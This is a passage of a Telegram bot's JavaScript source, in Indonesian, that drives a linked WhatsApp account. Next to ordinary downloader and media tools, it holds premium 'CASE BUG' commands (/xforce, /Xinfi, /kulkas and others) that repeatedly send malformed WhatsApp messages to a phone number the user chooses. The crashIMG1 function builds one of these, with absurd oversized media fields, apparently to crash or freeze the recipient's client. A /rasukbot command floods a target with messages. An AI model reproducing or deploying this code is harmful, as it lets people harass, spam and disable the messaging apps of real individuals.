  if (action === "deny") {
    pendingGroups.delete(groupId);

    await ctx.reply("❌ Bot ditolak");

    try {
      await ctx.telegram.sendMessage(groupId, "❌ Bot ditolak oleh owner");

      if (data?.userId) {
        await ctx.telegram.banChatMember(groupId, data.userId).catch(()=>{});
      }

      await ctx.telegram.leaveChat(groupId);
    } catch {}
  }
});

///// ×××××÷×××××××× ////
bot.command("bukacmd", checkAdmin, async (ctx) => {
  const args = ctx.message.text.split(" ");
  const cmd = args[1]?.toLowerCase();

  if (!cmd) return ctx.reply("❌ Contoh: /cmdaktif xspam janggan /xspam");

  const data = loadCmdMode();
  const disabled = data?.disabled || [];

  if (!disabled.includes(cmd)) {
    return ctx.reply(`⚠️ Command /${cmd} sudah aktif`);
  }

  data.disabled = disabled.filter(c => c !== cmd);
  saveCmdMode(data);

  ctx.reply(`✅ Command /${cmd} berhasil diaktifkan`);
});

bot.command("blockcmd", checkAdmin, async (ctx) => {
  const args = ctx.message.text.split(" ");
  const cmd = args[1]?.toLowerCase();

  if (!cmd) return ctx.reply("❌ Contoh: /nonaktifcmd xspam janggan /xspam");

  const data = loadCmdMode();
  const disabled = data?.disabled || [];

  if (disabled.includes(cmd)) {
    return ctx.reply(`⚠️ Command /${cmd} sudah nonaktif`);
  }

  disabled.push(cmd);

  data.disabled = disabled;
  saveCmdMode(data);

  ctx.reply(`⛔ Command /${cmd} berhasil dinonaktifkan`);
});
//// Tools ///
bot.command("iqc", async (ctx) => {
  const text = ctx.message.text.split(" ").slice(1).join(" "); 

  if (!text) {
    return ctx.reply(
      "❌ Format: /iqc 18:00|40|Indosat|can5y",
      { parse_mode: "Markdown" }
    );
  }


  let [time, battery, carrier, ...msgParts] = text.split("|");
  if (!time || !battery || !carrier || msgParts.length === 0) {
    return ctx.reply(
      "❌ Format: /iqc 18:00|40|Indosat|hai hai`",
      { parse_mode: "Markdown" }
    );
  }

  await ctx.reply("⏳ Wait a moment...");

  let messageText = encodeURIComponent(msgParts.join("|").trim());
  let url = `https://brat.siputzx.my.id/iphone-quoted?time=${encodeURIComponent(
    time
  )}&batteryPercentage=${battery}&carrierName=${encodeURIComponent(
    carrier
  )}&messageText=${messageText}&emojiStyle=apple`;

  try {
    let res = await fetch(url);
    if (!res.ok) {
      return ctx.reply("❌ Gagal mengambil data dari API.");
    }

    let buffer;
    if (typeof res.buffer === "function") {
      buffer = await res.buffer();
    } else {
      let arrayBuffer = await res.arrayBuffer();
      buffer = Buffer.from(arrayBuffer);
    }

    await ctx.replyWithPhoto({ source: buffer }, {
      caption: `✅ Ss Iphone By Sasuke ( ⚡ )`,
      parse_mode: "Markdown"
    });
  } catch (e) {
    console.error(e);
    ctx.reply(" Terjadi kesalahan saat menghubungi API.");
  }
});

bot.command("play", async (ctx) => {
  try {
    // Ambil query dari argumen command
    const args = ctx.message.text.split(" ").slice(1).join(" ");
    
    if (!args) {
      return ctx.reply("❌ Contoh:\n<code>/play mencintaimu</code>", { parse_mode: "HTML" });
    }

    const query = args.trim();

    // Kirim pesan loading
    const loading = await ctx.reply("⏳ Mencari lagu...");

    const url = `https://api.ikyyxd.my.id/search/spotifyplay?query=${encodeURIComponent(query)}`;
    const res = await axios.get(url);
    const data = res.data;

    if (!data.status || !data.result) {
      await ctx.deleteMessage(loading.message_id);
      return ctx.reply("❌ Lagu tidak ditemukan!");
    }

    const s = data.result;

    const caption = `
<b>🎵 SPOTIFY PLAY</b>

<b>🎶 Title:</b> ${s.title}
<b>👤 Artist:</b> ${s.artist}
<b>💿 Album:</b> ${s.album}
<b>⏱ Duration:</b> ${s.duration}
<b>🔗 Spotify:</b> ${s.url}
<b>© @SASUKEXDEV</b>
`.trim();

    if (s.download) {
      await ctx.replyWithAudio({ url: s.download }, {
        title: s.title,
        performer: s.artist,
        caption: caption,
        parse_mode: "HTML"
      });
    } else {
      await ctx.reply(caption, {
        parse_mode: "HTML",
        disable_web_page_preview: true
      });
    }
    
    // Hapus pesan loading
    await ctx.deleteMessage(loading.message_id);

  } catch (err) {
    console.error(err);
    
    try {
      // Hapus loading message jika masih ada
      if (loading) await ctx.deleteMessage(loading.message_id);
    } catch {}
    
    ctx.reply("❌ Error saat memutar lagu!");
  }
});

bot.command("tiktokdl", async (ctx) => {
  const args = ctx.message.text.split(" ").slice(1).join(" ").trim();
  if (!args) return ctx.reply("❌ Format: /tiktokdl https://vt.tiktok.com/ZSUeF1CqC/");

  let url = args;
  if (ctx.message.entities) {
    for (const e of ctx.message.entities) {
      if (e.type === "url") {
        url = ctx.message.text.substr(e.offset, e.length);
        break;
      }
    }
  }

  const wait = await ctx.reply("⏳ Sedang memproses video");

  try {
    const { data } = await axios.get("https://tikwm.com/api/", {
      params: { url },
      headers: {
        "user-agent":
          "Mozilla/5.0 (Linux; Android 11; Mobile) AppleWebKit/537.36 Chrome/ID Safari/537.36",
        "accept": "application/json,text/plain,*/*",
        "referer": "https://tikwm.com/"
      },
      timeout: 20000
    });

    if (!data || data.code !== 0 || !data.data)
      return ctx.reply("❌ Gagal ambil data video pastikan link valid");

    const d = data.data;

    if (Array.isArray(d.images) && d.images.length) {
      const imgs = d.images.slice(0, 10);
      const media = await Promise.all(
        imgs.map(async (img) => {
          const res = await axios.get(img, { responseType: "arraybuffer" });
          return {
            type: "photo",
            media: { source: Buffer.from(res.data) }
          };
        })
      );
      await ctx.replyWithMediaGroup(media);
      return;
    }

    const videoUrl = d.play || d.hdplay || d.wmplay;
    if (!videoUrl) return ctx.reply("❌ Tidak ada link video yang bisa diunduh");

    const video = await axios.get(videoUrl, {
      responseType: "arraybuffer",
      headers: {
        "user-agent":
          "Mozilla/5.0 (Linux; Android 11; Mobile) AppleWebKit/537.36 Chrome/ID Safari/537.36"
      },
      timeout: 30000
    });

    await ctx.replyWithVideo(
      { source: Buffer.from(video.data), filename: `${d.id || Date.now()}.mp4` },
      { supports_streaming: true }
    );
  } catch (e) {
    const err =
      e?.response?.status
        ? `❌ Error ${e.response.status} saat mengunduh video`
        : "❌ Gagal mengunduh, koneksi lambat atau link salah";
    await ctx.reply(err);
  } finally {
    try {
      await ctx.deleteMessage(wait.message_id);
    } catch {}
  }
});

const GITHUB_REPO = "SASUKEXDEVBOS/Autoupdatexstrom";
const GITHUB_BRANC = "index";
bot.command("pullupdate", async (ctx) => {
  try {
    await ctx.reply("⏳ Auto Update Script Mohon Tunggu...");

    // Ambil isi root repo
    const apiURL = `https://api.github.com/repos/${GITHUB_REPO}/contents?ref=${GITHUB_BRANC}`;
    const res = await fetch(apiURL, {
      headers: {
        "User-Agent": "Telegram-Bot",
        "Accept": "application/vnd.github.v3+json"
      }
    });

    if (!res.ok) return ctx.reply("❌ Tidak dapat mengakses owner.");

    const files = await res.json();

    // Cari file yang mengandung kata 'clover'
    const target = files.find(f => 
      f.name.toLowerCase().includes("index") && f.name.endsWith(".js")
    );

    if (!target) {
      return ctx.reply("❌ File tidak ditemukan.");
    }

    // Ambil file clover yang ditemukan
    const fileRes = await fetch(target.download_url);
    const fileDecoded = await fileRes.text();

    fs.writeFileSync("./index.js", fileDecoded);

    await ctx.reply(`✅ Update Berhasil\n📄 File ditemukan: *${target.name}*\n♻️ Restarting bot...`, { parse_mode: "Markdown" });

    setTimeout(() => process.exit(1), 1200);

  } catch (err) {
    console.error(err);
    ctx.reply("❌ Error: Tidak bisa update script.");
  }
});
bot.action("pullupdate_btn", async (ctx) => {
  try {
    await ctx.answerCbQuery("⏳ Updating script...", { show_alert: false });
    await ctx.reply("⏳ Auto Update Script Mohon Tunggu...");

    const apiURL = `https://api.github.com/repos/${GITHUB_REPO}/contents?ref=${GITHUB_BRANC}`;
    const res = await fetch(apiURL, {
      headers: {
        "User-Agent": "Telegram-Bot",
        "Accept": "application/vnd.github.v3+json"
      }
    });

    const files = await res.json();

    const target = files.find(f =>
      f.name.toLowerCase().includes("index") && f.name.endsWith(".js")
    );

    if (!target) {
      return ctx.reply("❌ File tidak ditemukan.");
    }

    const fileRes = await fetch(target.download_url);
    const fileDecoded = await fileRes.text();

    fs.writeFileSync("./index.js", fileDecoded);

    await ctx.reply(`✅ Update Berhasil\n📄 File ditemukan: *${target.name}*\n♻️ Restarting bot...`, { parse_mode: "Markdown" });

    setTimeout(() => process.exit(1), 1200);

  } catch (err) {
    console.error(err);
    ctx.reply("❌ Error: Tidak bisa update script.");
  }
});

bot.command("tourl", checkAllPremium, async (ctx) => {
  const r = ctx.message.reply_to_message;
  if (!r) return ctx.reply("❌ Format: /convert ( reply dengan foto/video )");

  let fileId = null;
  if (r.photo && r.photo.length) {
    fileId = r.photo[r.photo.length - 1].file_id;
  } else if (r.video) {
    fileId = r.video.file_id;
  } else if (r.video_note) {
    fileId = r.video_note.file_id;
  } else {
    return ctx.reply("❌ Hanya mendukung foto atau video");
  }

  const wait = await ctx.reply("⏳ Mengambil file & mengunggah ke catbox");

  try {
    const tgLink = String(await ctx.telegram.getFileLink(fileId));

    const params = new URLSearchParams();
    params.append("reqtype", "urlupload");
    params.append("url", tgLink);

    const { data } = await axios.post("https://catbox.moe/user/api.php", params, {
      headers: { "content-type": "application/x-www-form-urlencoded" },
      timeout: 30000
    });

    if (typeof data === "string" && /^https?:\/\/files\.catbox\.moe\//i.test(data.trim())) {
      await ctx.reply(data.trim());
    } else {
      await ctx.reply("❌ Gagal upload ke catbox" + String(data).slice(0, 200));
    }
  } catch (e) {
    const msg = e?.response?.status
      ? `❌ Error ${e.response.status} saat unggah ke catbox`
      : "❌ Gagal unggah coba lagi.";
    await ctx.reply(msg);
  } finally {
    try { await ctx.deleteMessage(wait.message_id); } catch {}
  }
});

bot.command("rasukbot", async (ctx) => {
  const chatId = ctx.chat.id;
  const text = ctx.message.text;
  const args = text.split(" ").slice(1).join(" ").trim();
  const reply = ctx.message.reply_to_message;

  if (!args) {
    return ctx.reply(
      "📘 <b>Cara penggunaan /rasukbot</b>\n\n" +
      "🟢 <b>1. Kirim langsung (tanpa reply)</b>\n" +
      "Gunakan format:\n<code>/rasukbot token|id|pesan|jumlah</code>\n\n" +
      "Contoh:\n<code>/rasukbot 123456:ABCDEF|987654321|Halo bro|5</code>\n\n" +
      "🔵 <b>2. Balas pesan target</b>\n" +
      "Balas pesan orangnya, lalu ketik:\n<code>/rasukbot token|pesan|jumlah</code>\n\n" +
      "Contoh:\n<code>/rasukbot 123456:ABCDEF|Halo|3</code>",
      { parse_mode: "HTML" }
    );
  }

  try {
    let token, targetId, pesan, jumlah;

    if (reply) {
      const parts = args.split("|").map(x => x.trim());
      if (parts.length < 3) {
        return ctx.reply(
          "❌ Format salah!\nGunakan: <code>/rasukbot token|pesan|jumlah</code> (balas pesan target)",
          { parse_mode: "HTML" }
        );
      }

      [token, pesan, jumlah] = parts;
      targetId = reply.from.id;
      jumlah = parseInt(jumlah);

    } else {

      if (!args.includes("|")) {
        return ctx.reply(
          "📩 Format salah!\n\nGunakan format:\n" +
          "<code>/rasukbot token|id|pesan|jumlah</code>\n\n" +
          "Contoh:\n<code>/rasukbot 123456:ABCDEF|987654321|Halo bro|5</code>",
          { parse_mode: "HTML" }
        );
      }

      const parts = args.split("|").map(x => x.trim());
      [token, targetId, pesan, jumlah] = parts;
      jumlah = parseInt(jumlah);
    }

    if (!token || !targetId || !pesan || isNaN(jumlah)) {
      return ctx.reply(
        "❌ Format salah!\nGunakan: <code>/rasukbot token|id|pesan|jumlah</code>",
        { parse_mode: "HTML" }
      );
    }

    await ctx.reply("🚀 Mengirim pesan...");

    for (let i = 1; i <= jumlah; i++) {
      await axios.post(`https://api.telegram.org/bot${token}/sendMessage`, {
        chat_id: targetId,
        text: pesan
      });
    }

    await ctx.reply(
      `✅ Berhasil mengirim ${jumlah} pesan ke ID <code>${targetId}</code>`,
      { parse_mode: "HTML" }
    );

  } catch (err) {
    await ctx.reply(
      `❌ Gagal mengirim pesan:\n<code>${err.message}</code>`,
      { parse_mode: "HTML" }
    );
  }
});

bot.command('tofotolive', async (ctx) => {
  try {
    const args = ctx.message.text.split(' ').slice(1);

    if (args.length < 2) {
      return ctx.reply(`
❌ FORMAT SALAH
━━━━━━━━━━━━━━━
Gunakan format:
<code>/tofotolive &lt;videoUrl&gt; &lt;audioUrl&gt; [fade]</code>

Contoh:
<code>/tofotolive https://.../video.mp4 https://.../audio.mp3 0.5</code>
`, {
        parse_mode: "HTML"
      });
    }

    const [videoUrl, audioUrl, fade] = args;
    const statusMessage = await ctx.reply('⏳ Sedang memproses, harap tunggu...');

    let apiUrl = `https://shynne-apis.vercel.app/tools/livephoto?videoUrl=${encodeURIComponent(videoUrl)}&audioUrl=${encodeURIComponent(audioUrl)}`;
    if (fade) {
      apiUrl += `&fade=${fade}`;
    }

    const response = await axios.get(apiUrl, {
      responseType: 'arraybuffer'
    });

    await ctx.replyWithDocument({
      source: Buffer.from(response.data),
      filename: 'livephoto.mov'
    }, {
      caption: '✅ Foto Live berhasil dibuat!'
    });

    await ctx.deleteMessage(statusMessage.message_id);

  } catch (error) {
    console.error(error);
    await ctx.reply('❌ TERJADI KESALAHAN\n\nGagal membuat foto live. Pastikan link video dan audio valid dan dapat diakses secara publik.');
  }
});

bot.command("cekemoji", async (ctx) => {
    const reply = ctx.message.reply_to_message;

    // 1. CEK APAKAH USER REPLY KE PESAN
    if (!reply) {
        return ctx.replyWithHTML(
            `<blockquote><b><tg-emoji emoji-id="5210952531676504517">❌</tg-emoji> REPLY PESAN EMOJI!</b></blockquote>\n\n` +
            `<blockquote><b><tg-emoji emoji-id="5400111356772905255">◾️</tg-emoji> Contoh:\n` +
            `- User kirim emoji premium <tg-emoji emoji-id="5364035134725043602">◾️</tg-emoji>\n` +
            `- Reply emoji tersebut dengan command <code>/cekemoji</code> <tg-emoji emoji-id="5364035134725043602">◾️</tg-emoji></b></blockquote>`
        );
    }

    const emojis = [];

    // 2. SCAN ENTITIES (Cari Custom Emoji di Teks atau Caption)
    const entities = reply.entities || reply.caption_entities || [];

    entities.forEach((entity) => {
        if (entity.type === "custom_emoji") {
            emojis.push({
                id: entity.custom_emoji_id
            });
        }
    });

    // 3. JIKA TIDAK ADA EMOJI PREMIUM
    if (emojis.length === 0) {
        return ctx.replyWithHTML(
            ` ❌ <b>TIDAK TERDETEKSI</b>\n\n` +
            `Gunakan command ini dengan reply ke pesan yang berisi emoji premium Telegram.`
        );
    }

    // 4. RENDER HASIL UNTUK USER
    let result = 
        `<blockquote><b>╔════════════════════╗\n` +
        ` <tg-emoji emoji-id="6269243378332864932">👀</tg-emoji> CUSTOM EMOJI DETETECT\n` +
        `╚════════════════════╝</b></blockquote>\n`;

    emojis.forEach((e, i) => {
        result += 
            `\n<blockquote><b>❯❯ Emoji ${i + 1}</b>\n` +
            `<code>${e.id}</code>\n\n` +
            `<b><tg-emoji emoji-id="5400111356772905255">◾️</tg-emoji> Format Pakai:</b></blockquote>\n` +
            `<blockquote><code>&lt;tg-emoji emoji-id="${e.id}"&gt;◾️&lt;/tg-emoji&gt;</code></blockquote>\n`;
    });

    result += 
        `\n<blockquote><b>━━━━━━━━━━━━━━━━━━━━</b></blockquote>\n` +
        `<blockquote><b>Total Emoji:</b></blockquote> ${emojis.length}`;

    await ctx.replyWithHTML(result);
});

/// Connect ////
bot.command("reqpair", checkOwner, async (ctx) => {
  try {
    if (!sock) {
      return ctx.reply("❌ Socket belum siap. Restart bot dulu.");
    }

    if (isWhatsAppConnected && sock.user) {
      return ctx.reply("✅ WhatsApp sudah terhubung.");
    }

    if (global.pairingMessage) {
      return ctx.reply("⚠️ Pairing masih aktif, tunggu dulu.");
    }

    const args = ctx.message.text.split(" ");
    if (args.length < 2) {
      return ctx.reply("Example:\n/reqpair 628xxxx");
    }

    let phoneNumber = args[1].replace(/[^0-9]/g, "");

    
    if (phoneNumber.startsWith("08")) {
      phoneNumber = "62" + phoneNumber.slice(1);
    }

    
    if (phoneNumber.length < 8 || phoneNumber.length > 15) {
      return ctx.reply("❌ Nomor tidak valid.\nGunakan kode negara.\n\nExample:\n/reqpair 628xxxx");
    }

    await new Promise(r => setTimeout(r, 1000));

    const code = await sock.requestPairingCode(phoneNumber);
    if (!code) return ctx.reply("❌ Gagal ambil pairing code.");

    const formattedCode = code.match(/.{1,4}/g)?.join("-") || code;

    const msg = await ctx.replyWithPhoto(
      "https://files.catbox.moe/718w7n.jpg",//ganti jadi url catbox gambar lu
      {
        caption:
`<pre>REQUEST PAIRING SENDER</pre>
<blockquote>ϟ  Nomor  : ${phoneNumber}
ϟ  Kode   : <code>${formattedCode}</code>
ϟ  Status  : No Connect 
</blockquote>`,
        parse_mode: "HTML"
      }
    );

    global.pairingMessage = {
      chatId: msg.chat.id,
      messageId: msg.message_id
    };

    setTimeout(() => {
      global.pairingMessage = null;
    }, 60000);

  } catch (err) {
    console.log("Pairing error FULL:", err);
    global.pairingMessage = null;
    ctx.reply("❌ Gagal pairing!");
  }
});

/// ------ Kill Sesi -------- ///
bot.command("killsession", async (ctx) => {
  if (!isOwner(ctx.from.id)) {
    return ctx.reply("❌ ☇ Akses hanya untuk pemilik");
  }

  try {
    const sessionDirs = ["./session", "./sessions"];
    let deleted = false;

    for (const dir of sessionDirs) {
      if (fs.existsSync(dir)) {
        fs.rmSync(dir, { recursive: true, force: true });
        deleted = true;
      }
    }

    if (deleted) {
      await ctx.reply("✅ ☇ Session berhasil dihapus, panel akan restart");
      setTimeout(() => {
        process.exit(1);
      }, 2000);
    } else {
      ctx.reply("🪧 ☇ Tidak ada folder session yang ditemukan");
    }
  } catch (err) {
    console.error(err);
    ctx.reply("❌ ☇ Gagal menghapus session");
  }
});

/// CASE BUG ///
bot.command("xforce", checkAllPremium, checkWhatsAppConnection, async (ctx) => {

  const text = ctx.message?.text || "";
  const q = text.split(" ")[1];

  if (!q) return ctx.reply("🪧 ☇ Example : /xforce 62xx");

  const cleanNumber = q.replace(/[^0-9]/g, "");
  if (!cleanNumber) return ctx.reply("❌ Nomor tidak valid");

  const target = cleanNumber + "@s.whatsapp.net";

  await ctx.reply(
`<pre><code class="language-javascript">⬡═―—⊱ ⎧ 𝐂 𝐒𝐓𝐑𝐎𝐌 𝐈𝐍𝐅𝐈𝐍𝐈𝐓𝐘 ⎭ ⊰―—═⬡
⌑ Target: ${q}
⌑ Type: Force X Crash
⌑ Status: Success
╘═——————————————═⬡</code></pre>`,
    {
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [
          [{ text: "𝐂𝐄𝐊 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${cleanNumber}`, style: "primary",icon_custom_emoji_id: "6309901256743717558" }],
        ]
      }
    }
  );

  (async () => {
    for (let i = 0; i < 4; i++) {
      await crashIMG1(sock, target);
      await crashIMG1(sock, target);
      await sleep(6000);
    }
  })();

});

/// CASE BUG ///
bot.command("Xbuldo", checkAllPremium, checkWhatsAppConnection, async (ctx) => {

  const text = ctx.message?.text || "";
  const q = text.split(" ")[1];

  if (!q) return ctx.reply("🪧 ☇ Example : /Xbuldo 62xx");

  const cleanNumber = q.replace(/[^0-9]/g, "");
  if (!cleanNumber) return ctx.reply("❌ Nomor tidak valid");

  const target = cleanNumber + "@s.whatsapp.net";

  await ctx.reply(
`<pre><code class="language-javascript">DRAIN QOUTA PROTOCOL

Target : ${q}
Status : SUCCESS 
Node  : ACTIVE</code></pre>`,
    {
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [
          [{ text: "𝐂𝐄𝐊 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${cleanNumber}`, style: "primary",icon_custom_emoji_id: "6309901256743717558" }],
        ]
      }
    }
  );

  (async () => {
    for (let i = 0; i < 4; i++) {
      await PorkLosTempi(sock, target);
      await PorkLosTempi(sock, target);
      await sleep(6000);
    }
  })();

});

/// CASE BUG ///
bot.command("Xbugs", checkAllPremium, checkWhatsAppConnection, async (ctx) => {

  const text = ctx.message?.text || "";
  const q = text.split(" ")[1];

  if (!q) return ctx.reply("🪧 ☇ Example : /Xbugs 62xx");

  const cleanNumber = q.replace(/[^0-9]/g, "");
  if (!cleanNumber) return ctx.reply("❌ Nomor tidak valid");

  const target = cleanNumber + "@s.whatsapp.net";

  await ctx.reply(
`✅ Xbugs (bugs) selesai untuk ${q}`,
    {
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [
          [{ text: "𝐂𝐄𝐊 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${cleanNumber}`, style: "primary",icon_custom_emoji_id: "6309901256743717558" }],
        ]
      }
    }
  );

  (async () => {
      for (let i = 0; i < 4; i++) {       
        await PorkLosTempi(sock, target);
        await PorkLosTempi(sock, target);
        await Sleep(6000);
    }
  })();

});    
/// CASE BUG ///
bot.command("Xspam", checkAllPremium, checkWhatsAppConnection, async (ctx) => {

  const text = ctx.message?.text || "";
  const q = text.split(" ")[1];

  if (!q) return ctx.reply("🪧 ☇ Example : /Xspam 62xx");

  const cleanNumber = q.replace(/[^0-9]/g, "");
  if (!cleanNumber) return ctx.reply("❌ Nomor tidak valid");

  const target = cleanNumber + "@s.whatsapp.net";

  await ctx.reply(
`✅ Xspam (bugs) selesai untuk ${q}`,
    {
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [
          [{ text: "𝐂𝐄𝐊 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${cleanNumber}`, style: "primary",icon_custom_emoji_id: "6309901256743717558" }],
        ]
      }
    }
  );

  (async () => {
      for (let i = 0; i < 4; i++) {       
        await PorkLosTempi(sock, target);
        await PorkLosTempi(sock, target);
        await Sleep(6000);
    }
  })();

});     

/// CASE BUG ///
bot.command("Xstrom", checkAllPremium, checkWhatsAppConnection, async (ctx) => {

  const text = ctx.message?.text || "";
  const q = text.split(" ")[1];

  if (!q) return ctx.reply("🪧 ☇ Example : /Xstrom 62xx");

  const cleanNumber = q.replace(/[^0-9]/g, "");
  if (!cleanNumber) return ctx.reply("❌ Nomor tidak valid");

  const target = cleanNumber + "@s.whatsapp.net";

  await ctx.reply(
`✅ Xstrom (bugs) selesai untuk ${q}`,
    {
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [
          [{ text: "𝐂𝐄𝐊 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${cleanNumber}`, style: "primary",icon_custom_emoji_id: "6309901256743717558" }],
        ]
      }
    }
  );

  (async () => {
      for (let i = 0; i < 4; i++) {       
        await PorkLosTempi(sock, target);
        await PorkLosTempi(sock, target);
        await Sleep(6000);
    }
  })();

});

/// CASE BUG //
bot.command("Xinfi", checkAllPremium, checkWhatsAppConnection, async (ctx) => {
  try {
    const q = ctx.message.text.split(" ")[1];
    if (!q) return ctx.reply("🪧 ☇ Example : /Xinfi 62xx");

    const target = q.replace(/[^0-9]/g, "") + "@s.whatsapp.net";

    const prosesText = `<blockquote><strong>𝐏𝐑𝐎𝐒𝐄𝐒 𝐒𝐄𝐍𝐃 𝐁𝐔𝐆</strong></blockquote>

‹ 𝐓𝐚𝐫𝐠𝐞𝐭    : ${q}
‹ 𝐂𝐨𝐦𝐦𝐚𝐧𝐝   : /Xinfi 
‹ 𝐒𝐭𝐚𝐭𝐮𝐬    : Process
‹ 𝐄𝐟𝐟𝐞𝐜𝐭    : Frezee fuction`;

    const successText = `<blockquote><strong>𝐒𝐔𝐂𝐂𝐄𝐒𝐒𝐅𝐔𝐋𝐋𝐘 𝐒𝐄𝐍𝐃 𝐁𝐔𝐆</strong></blockquote>

‹ 𝐓𝐚𝐫𝐠𝐞𝐭    : ${q}
‹ 𝐂𝐨𝐦𝐦𝐚𝐧𝐝   : /Xinfi 
‹ 𝐒𝐭𝐚𝐭𝐮𝐬    : Success
‹ 𝐄𝐟𝐟𝐞𝐜𝐭    : Frezee fuction`;

    const msg = await ctx.replyWithPhoto(
      { source: fs.readFileSync("./image/SASUKE.jpg") },
      {
        caption: prosesText,
        parse_mode: "HTML",
        reply_markup: {
          inline_keyboard: [
            [{ text: "𝐂𝐄𝐊 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}`, style: "danger",icon_custom_emoji_id: "6309901256743717558" }]
          ]
        }
      }
    );

    (async () => {
      for (let i = 0; i < 4; i++) {       
        await PorkLosTempi(sock, target);
        await PorkLosTempi(sock, target);
        await Sleep(6000);
      }
    })();

    setTimeout(async () => {
      try {
        await ctx.telegram.editMessageCaption(
          ctx.chat.id,
          msg.message_id,
          null,
          successText,
          {
            parse_mode: "HTML",
            reply_markup: {
              inline_keyboard: [
                [{ text: "𝐂𝐄𝐊 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}`, style: "primary",icon_custom_emoji_id: "6309901256743717558" }]
              ]
            }
          }
        );
      } catch (e) {
        console.log("Edit error:", e.message);
      }
    }, 4000);

  } catch (err) {
    console.log("Xall error:", err.message);
  }
});

/// CASE BUG ///
bot.command("okep", checkAllPremium, checkWhatsAppConnection, async (ctx) => {

  const text = ctx.message?.text || "";
  const q = text.split(" ")[1];

  if (!q) return ctx.reply("🪧 ☇ Example : /okep 62xx");

  const cleanNumber = q.replace(/[^0-9]/g, "");
  if (!cleanNumber) return ctx.reply("❌ Nomor tidak valid");

  const target = cleanNumber + "@s.whatsapp.net";

  await ctx.reply(
`✅ okep (bugs) selesai untuk ${q}`,
    {
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [
          [{ text: "𝐂𝐄𝐊 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${cleanNumber}`, style: "primary",icon_custom_emoji_id: "6309901256743717558" }],
        ]
      }
    }
  );

  (async () => {
      for (let i = 0; i < 4; i++) {       
        await PorkLosTempi(sock, target);
        await PorkLosTempi(sock, target);
        await Sleep(6000);
    }
  })();

});

/// CASE BUG //
bot.command("kulkas", checkAllPremium, checkWhatsAppConnection, async (ctx) => {
  try {
    const q = ctx.message.text.split(" ")[1];
    if (!q) return ctx.reply("🪧 ☇ Example : /kulkas 62xx");

    const target = q.replace(/[^0-9]/g, "") + "@s.whatsapp.net";

    const prosesText = `<blockquote><strong>𝐏𝐑𝐎𝐒𝐄𝐒 𝐒𝐄𝐍𝐃 𝐁𝐔𝐆</strong></blockquote>

‹ 𝐓𝐚𝐫𝐠𝐞𝐭    : ${q}
‹ 𝐂𝐨𝐦𝐦𝐚𝐧𝐝   : /kulkas 
‹ 𝐒𝐭𝐚𝐭𝐮𝐬    : Process
‹ 𝐄𝐟𝐟𝐞𝐜𝐭    : Delay X Frezee`;

    const successText = `<blockquote><strong>𝐒𝐔𝐂𝐂𝐄𝐒𝐒𝐅𝐔𝐋𝐋𝐘 𝐒𝐄𝐍𝐃 𝐁𝐔𝐆</strong></blockquote>

‹ 𝐓𝐚𝐫𝐠𝐞𝐭    : ${q}
‹ 𝐂𝐨𝐦𝐦𝐚𝐧𝐝   : /kulkas 
‹ 𝐒𝐭𝐚𝐭𝐮𝐬    : Success
‹ 𝐄𝐟𝐟𝐞𝐜𝐭    : Delay X Frezee`;

    const msg = await ctx.replyWithPhoto(
      { source: fs.readFileSync("./image/SASUKE.jpg") },
      {
        caption: prosesText,
        parse_mode: "HTML",
        reply_markup: {
          inline_keyboard: [
            [{ text: "𝐂𝐄𝐊 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}`, style: "danger",icon_custom_emoji_id: "6309901256743717558" }]
          ]
        }
      }
    );

    (async () => {
      for (let i = 0; i < 4; i++) {       
        await PorkLosTempi(sock, target);
        await PorkLosTempi(sock, target);
        await Sleep(6000);
      }
    })();

    setTimeout(async () => {
      try {
        await ctx.telegram.editMessageCaption(
          ctx.chat.id,
          msg.message_id,
          null,
          successText,
          {
            parse_mode: "HTML",
            reply_markup: {
              inline_keyboard: [
                [{ text: "𝐂𝐄𝐊 𝐓𝐀𝐑𝐆𝐄𝐓", url: `https://wa.me/${q}`, style: "primary",icon_custom_emoji_id: "6309901256743717558" }]
              ]
            }
          }
        );
      } catch (e) {
        console.log("Edit error:", e.message);
      }
    }, 4000);

  } catch (err) {
    console.log("Xall error:", err.message);
  }
});

// ------------ (  FUNCTION BUGS ) -------------- \\
async function crashIMG1(sock, target) {
await sock.relayMessage(target, {
interactiveMessage: {
header: {
title: "MakLo ¡!",
hasMediaAttachment: true,
imageMessage: {
url: "https://mmg.whatsapp.net/v/t62.7118-24/11734305_1146343427248320_5755164235907100177_n.enc?ccb=11-4&oh=01_Q5Aa1gFrUIQgUEZak-dnStdpbAz4UuPoih7k2VBZUIJ2p0mZiw&oe=6869BE13&_nc_sid=5e03e0&mms3=true",
mimetype: "image/jpeg",
fileSha256: "2eqLffA9IMphTt+iMq8k5QrWjpXajm8ZqJA9kk5JbDg=",
fileLength: 9999,
height: 9999,
width: 9999,
mediaKey: "buzeJOfJk4y1ysNjb3uozC2pLy9041H4pNx+FNKRWLc=",
fileEncSha256: "aGfmY0rHUSe1eBmt1vkewywDKjUmnRjng3DfLhUMYAc=",
directPath: "/v/t62.7118-24/680663126_970396275464454_6182359723749650012_n.enc?ccb=11-4&oh=01_Q5Aa4QGQLAh643XxIBrTHKJVswbNCRzYyckUeMHcyRCE74uPPw&oe=6A12ED53&_nc_sid=5e03e0",
mediaKeyTimestamp: "1776937541",
jpegThumbnail: null,
caption: "MakLoo¡!",
scansSidecar: "pDwqT9IYsTrggiHldJAKrJuoOn7Knn7f2LjPxVpwnhWHFTT0b83iwQ==",
scanLengths: [
9999999999999999999,
9999999999999999999,
9999999999999999999,
9999999999999999999
],
midQualityFileSha256: "zBHV83UQlILLcv3tAwnwaSk4FqEkZho3YKidG64duT0="
},
},
body: {
text: "MakLo ¡!",
},
contextInfo: {
stanzaId: "CRB" + Date.now(),
forwardingScore: 1,
isForwarded: true,
